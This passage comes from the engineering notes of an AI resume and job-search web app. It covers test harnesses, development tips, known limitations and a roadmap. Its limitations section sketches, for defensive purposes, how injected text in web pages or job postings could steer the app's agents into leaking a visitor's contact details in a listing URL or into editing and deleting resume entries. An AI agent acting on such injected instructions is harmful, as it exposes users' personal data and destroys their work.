  exercised there. `probe-task.mjs` covers the server up to the model call and stops at
  the provider's key rejection. The worker's logs for the 2026-12-01 runs showed no run
  on the operator's key, no model request beyond those rejections, and no unmasked key.
  The probe also confirms that the server bundle with the Anthropic SDK starts in
  workerd (`GET /api/agent` 200) and that a fake Anthropic key on a direct task gets as
  far as the 401 and ends in `KEY_REJECTED`.
- The reading state while a PDF is parsed (spinner, locked buttons) was checked in code
  only; the fixture PDF is read too fast for a screen check to catch it.
- The LaTeX comparison harness from section 7 lived in the session's temporary folder
  and is not in the repository.
- Neither path has been run against a real model on this branch (§14).

`verify:free` runs the five that never call a model (browser, a11y, flows, canvas, probe)
against `cf:preview`. `verify:local` runs browser, a11y, checkmarks, and e2e against
`cf:preview`; `verify:prod` runs the a11y and e2e
passes against production. The model-calling harnesses bill the real provider key: run
the full production e2e once per release, and iterate on single scenarios
(`node scripts/verify/e2e.mjs <url> analyzer`) while debugging.

The two model-calling harnesses first read `GET /api/agent` (`scripts/verify/access.mjs`).
When AI is closed, or in invite mode without `AGENT_INVITE_CODE` in the harness's own
environment, they record one free check (the POST is refused with the expected code)
and skip their scenarios. In invite mode with the code set they send it as the body's
`inviteCode`. With `AGENT_TEST_API_KEY` set they run on that OpenAI key (BYOK) in any
mode, and that key is billed. It has to be an OpenAI key: both harnesses send chat,
which an Anthropic or Google key gets back as `KEY_TASKS_ONLY`. Local runs need `AGENT_ACCESS=open` in `.env.local`,
which `wrangler dev` reads.

The harnesses set `process.exitCode` and never call `process.exit()` after a fetch: on
Node 24.13 under Windows that aborts with a libuv assertion
(`UV_HANDLE_CLOSING`, exit code 127), which breaks the `&&` chain in `verify:local`.

Known nuance: a tool that fails through its `errorFunction` still streams as a normal
`tool_output` item, so its agent is still listed in `completedAgents` despite doing nothing. The
SDK item does not reliably distinguish that case, so it is accepted rather than
half-detected.

---

## 13. Development Notes

- **webpack only.** `next build --webpack` everywhere; Turbopack chunk output is
  incompatible with the OpenNext adapter.
- **Stray workerd processes** survive their parent wrangler on Windows and hold locks
  that produce `.open-next` EPERM build failures. `Get-Process workerd` then
  `Stop-Process -Name workerd -Force` before building.
- **Killing document listeners:** Next App Router hydrates with
  `hydrateRoot(document)`, so React's own listeners sit on `document`;
  `stopPropagation` cannot shield them from sibling document listeners. Global key
  handlers must branch on `e.target` (see `useModalOverlay`).
- **Color math:** computed styles come back as `oklch(...)`. To measure contrast,
  paint to a 1x1 canvas and read the sRGB pixel; never parse the string.
- **PowerShell 5.1** has no `&&`; scripts here are invoked through npm (cmd) or Git
  Bash.
- `npm run check:models` verifies configured model names with real inference calls;
  run it only when changing models.

---

## 14. Known Limitations and Future Work

### Current limitations

- **No accounts.** The resume lives only in the browser's localStorage; clearing site
  data or switching devices loses it (JSON export is the manual backup path).
- **Conversation retention is the provider's.** OpenAI's chained context expires
  roughly 30 days after the last response (Meta's window was not measured); the app
  then continues from the visible history only.
- **No global spending cap.** Limits are per request and per IP. The access gate is
  the only switch for the operator's key, so opening it to everyone
  (`AGENT_ACCESS=open`) should wait for a
  daily budget across all users (a Durable Object or D1 counter) and a bot check
  such as Turnstile.
- **Rate limiting is per-IP.** Users behind one NAT share a 20/min budget, and a
  distributed attacker is bounded per IP, not globally; there is no per-user budget
  without accounts. The binding also counts per Cloudflare location.
- **The response chain has no length cap.** With the operator key open, a client can
  keep extending one `lastResponseId` chain and add up to 60k characters of resume
  text per turn, so every later turn bills a larger context. Before reopening the
  operator key, return a signed `{responseId, turns, chars}` in `done` and refuse
  chains past a cap.
- **Job links are not limited to the run's citations.** `report_jobs` accepts any
  http/https URL the model writes. The server no longer opens such a URL on its own:
  the link check calls only rebuilt board API addresses, and a card runs a task at once
  only for a verified link (§10 Posting fetch). A page found by web search could still
  try prompt injection to make Job Scout put the visitor's contact details into a
  listing URL, which the card shows and the visitor might open or send from the posting
  form. Accepting only the run's `url_citation` addresses in `report_jobs` would close it.
- **A fake visitor key still triggers one posting fetch.** A key passes on its shape, so
  a direct task with a URL reads the posting before the provider rejects the key. The
  posting is no longer returned when no model call answered, but the GET itself goes
  out (bound by the URL guard and the per-IP rate limit).
- **Posting text can still steer an agent.** Match Strategy and Application Writer read
  `fetch_posting` results and can hand off to Resume Builder, which has tools that edit
  and delete entries. A direct match's `summary` goes into the bubble as written, and
  `matchScore` is a model number the code only clamps. Confirming how far an injected
  posting gets needs real calls with such a posting.
- **The link check fetches an Ashby board once per posting.** Ashby returns the whole
  board (up to 4 MB) per request, and several postings from one company mean several
  copies in memory and more latency. Fetching each board once per check would fix it.
- **Failed visitor-key calls are not counted.** On a visitor key, a call that ends in a
  4xx, a 5xx, or a timeout does not add to `requests` in the `[usage]` line.
- **The fabrication check is literal about numbers.** It reads "38%" and "38 percent"
  as different numbers and drops the suggestion.
- **The guided pipelines and the new tools have not met a real model.** Everything on
  `feat/guided-workspace` was tested with mocked model output and a mocked stream.
  Still to confirm with real calls: the OpenAI and Meta stream formats (whether Meta
  accepts `stream_options` and `reasoning_effort` on a streamed call); whether strict
  mode accepts the new tool schemas with defaulted fields (`offer_choices`); prompt
  quality (match summaries, bullet alternatives, letter length and tone,
  posting-based keywords); whether agents follow the `offer_choices` and
  `fetch_posting` rules; and how much latency the link check (up to 6s) adds to a job
  search. The output caps raised on 2026-12-01 (§6) are guesses until real calls show
  how much of each cap reasoning uses.
- **Anthropic and Google visitor keys have only met fake keys.** Confirming them needs
  a real Claude key and a real Gemini key, with the operator's approval. Anthropic:
  whether the account accepts `output_config.effort` and `fallbacks: 'default'`, whether
  the JSON instruction alone keeps replies inside the schemas without structured
  outputs, whether 240 s per response and 16,000 tokens are enough, and how `usage.iterations`,
  refusals, and fallbacks actually arrive. Google: whether `gemini-4-hydrogen` opens on
  the key; whether the endpoint accepts `response_format: json_object`,
  `max_completion_tokens`, `reasoning_effort`, and `stream_options`; whether parameter
  self-repair can read the parameter name from Gemini's 400 body; whether reasoning
  tokens use up the output budget first; and the shape of the stream's end and its usage
  chunk. For both, the quota, balance, and missing-model classifications follow the
  documentation and have not been seen in a real response.
- **Anthropic and Google keys run the guided tasks only.** Chat, job search, and
  building a resume by chat need the agent loop (Responses API, hosted web search,
  `previousResponseId`), which runs here only on the OpenAI and Meta Responses API. An Opus
  request that Anthropic's classifier refuses can be answered by a fallback model billed
  to the visitor, and the `[usage]` line still names `claude-opus-5-5` for it.
- **LaTeX output is verified on XeTeX only.** tectonic compiled every test document,
  but a pdfLaTeX compile (Overleaf's default engine) and a real Open in Overleaf
  submission have not been tried.
- **Some scripts vanish from the LaTeX PDF without a warning.** Latin Modern and
  UnBatang have no glyphs for Cyrillic, Simplified Chinese, Arabic, Hebrew, Devanagari,
  Thai, and similar scripts. The `.tex` switches to `xelatex` for them, which is the
  right engine, but the compile succeeds with only a "Missing character" line in the
  log and the letters are gone from the `.tex` and Overleaf PDFs. The preview and the
  in-app PDF use system fonts and show them, so the screen gives no warning. Hangul,
  kana, and Vietnamese are fine. Decorative symbols such as a check mark are dropped
  from the `.tex` on purpose, since the meaning stays.
- **Long unbroken tokens overflow in LaTeX.** A long URL or other token with no space
  wraps in the HTML twin but runs past the right margin in the LaTeX output, and the
  wide-line warning looks at header rows only.
- **Long header rows overflow.** The template's `tabular*` rows (title line, second
  line, project line) do not wrap, so a very long title or skills line runs past the
  right margin in both the `.tex` and the HTML twin. The preview warns and links to
  the entry; nothing shortens it automatically.
- **A wrapped contact line keeps its separator.** With five or so contact items at
  11pt the line wraps and the first line ends with a dangling `|`. The original
  template does the same. Fixing it means changing the `.tex` and the HTML twin
  together and re-running the comparison.
- **The in-app PDF button was checked up to the print call.** The harness intercepts
  `print()` and inspects the document handed to it; the browser's own print dialog was
  not driven. The same HTML printed by Chromium was compared with TeX in section 7.
- **The HTML twin is measured in Chromium only.** With `fill` between 1.00 and 1.01,
  `usePageFit` can report one page more than TeX. Safari and Firefox were not
  measured. Korean text falls back to a system font on screen (Malgun Gothic and the
  like) while TeX uses kotex with UnBatang, so the page meter for a Korean resume can
  differ from the `.tex` result.
- **Two rule scores on screen.** The rail rounds the rule score to a whole number and
  the Edit tab's rule check shows one decimal, so the same resume reads 57 in one and
  57.4 in the other.
- **The PDF reading state was checked in code only.** The spinner and locked buttons
  while a PDF is parsed did not show up in a screen run because the fixture PDF is read
  too fast.
- **UX items left for the next round** (from the 2026-12-01 visual review): the paper
  preview's text is about 8px at a 1440px window; the rail takes a lot of the width at
  768 and 1024px; a direct task can wait tens of seconds with little sense of progress;
  some touch targets on phones are under 44px; the empty Edit tab is hard to read; and
  the token line under every reply could be folded.
- **`setDefaultOpenAIClient` must stay unused.** The Agents SDK provider prefers a
  default client over the explicit key, so setting one would run visitor-key requests
  on that client's key.
- **Next.js 16.2.10 has open advisories** for features this app does not use (the
  built-in image optimizer, Server Actions, middleware, `next/og`, `use cache`);
  `/_next/image` here is OpenNext's pass-through. Upgrade before adopting any of them.
- **Sessions are device-local and single-conversation.** A new conversation discards
  the old one apart from the resume document.
- **ko/en only**, and resume conventions are US-market specific by design.
- **Search quality depends on the hosted web search tool**; there is no custom job
  board integration for search (the Greenhouse, Lever, and Ashby APIs are used only to
  read a posting the user points to).
- The site is intentionally `noindex` (robots disallow all but LinkedInBot) while it
  remains a portfolio deployment; `sitemap.ts` exists for when indexing opens.
- **The browser-printed PDF carries no AI metadata.** The print engine keeps only
  `<title>`. Writing XMP or an Info dictionary would need a PDF library (for example
  pdf-lib) and a generated PDF instead of the print dialog. A PDF compiled from the
  `.tex` export does carry it (`pdfinfo`).
- **AI marks on the resume are per field and local.** See Provenance in section 7 for
  the rules; marks do not follow a resume to another browser, and a JSON export cannot be
  imported back in the app (there is no import button), so `aiFields` in the file is for
  the reader only.

### Deferred from the 2026-07-21 audit (verified real, not yet fixed)

- **Static assets get no security headers.** `/_next/static/*`, images, and the
  manifest are served by the assets binding before the worker, so they miss the CSP /
  nosniff / HSTS set. Low risk (all repo-authored); close with a `public/_headers`
  file or a Cloudflare Transform Rule.
- **Incremental cache is `"dummy"`** (`open-next.config.ts`), so `/` and `/agent`
  re-render per request instead of serving cached HTML. Benign at current traffic;
  `staticAssetsIncrementalCache` is the zero-infra fix.
- **`report_match` chain ownership, `upsertListItem` at the 20-item cap, and
  duplicate-id list merges** are edge behaviors noted but judged too rare / too
  policy-dependent to change this pass.

### Planned improvements (not scheduled)

- Accounts with server-side resume and conversation storage
- Multiple saved resumes and target-role variants
- Additional locales

Next phases after `feat/guided-workspace` (order and scope undecided; each needs the
owner's approval because it calls models or costs money):

- **Phase 2, real-call verification and tuning:** run the guided tasks against the real
  providers, Claude and Gemini visitor keys included, and measure cost per task (the input for any pricing); move `resumeState`
  from the instructions to the input so the prompt cache survives resume edits; strict
  structured outputs; a separate fast model where quality allows; rewrite
  `verify-checkmarks.mjs`; add `task` scenarios to `e2e.mjs`.
- **Phase 3, data-backed job search:** provider board APIs (Greenhouse, Lever, Ashby)
  alongside web search, H-1B sponsor data, and `report_jobs` limited to the run's
  `url_citation` addresses.
- **Phase 4, paying for the operator key:** a paid pass, a daily operator-key budget
  (D1 or a Durable Object), Turnstile, and pricing and terms pages. Not decided; it
  waits on business registration and legal review.
- **TeX compile inside the app:** a browser WASM TeX (the SwiftLaTeX family is AGPL and
  fetches packages from a third-party server) or a compile container (cost not
  checked). Undecided; today the user compiles the `.tex` in Overleaf or locally.
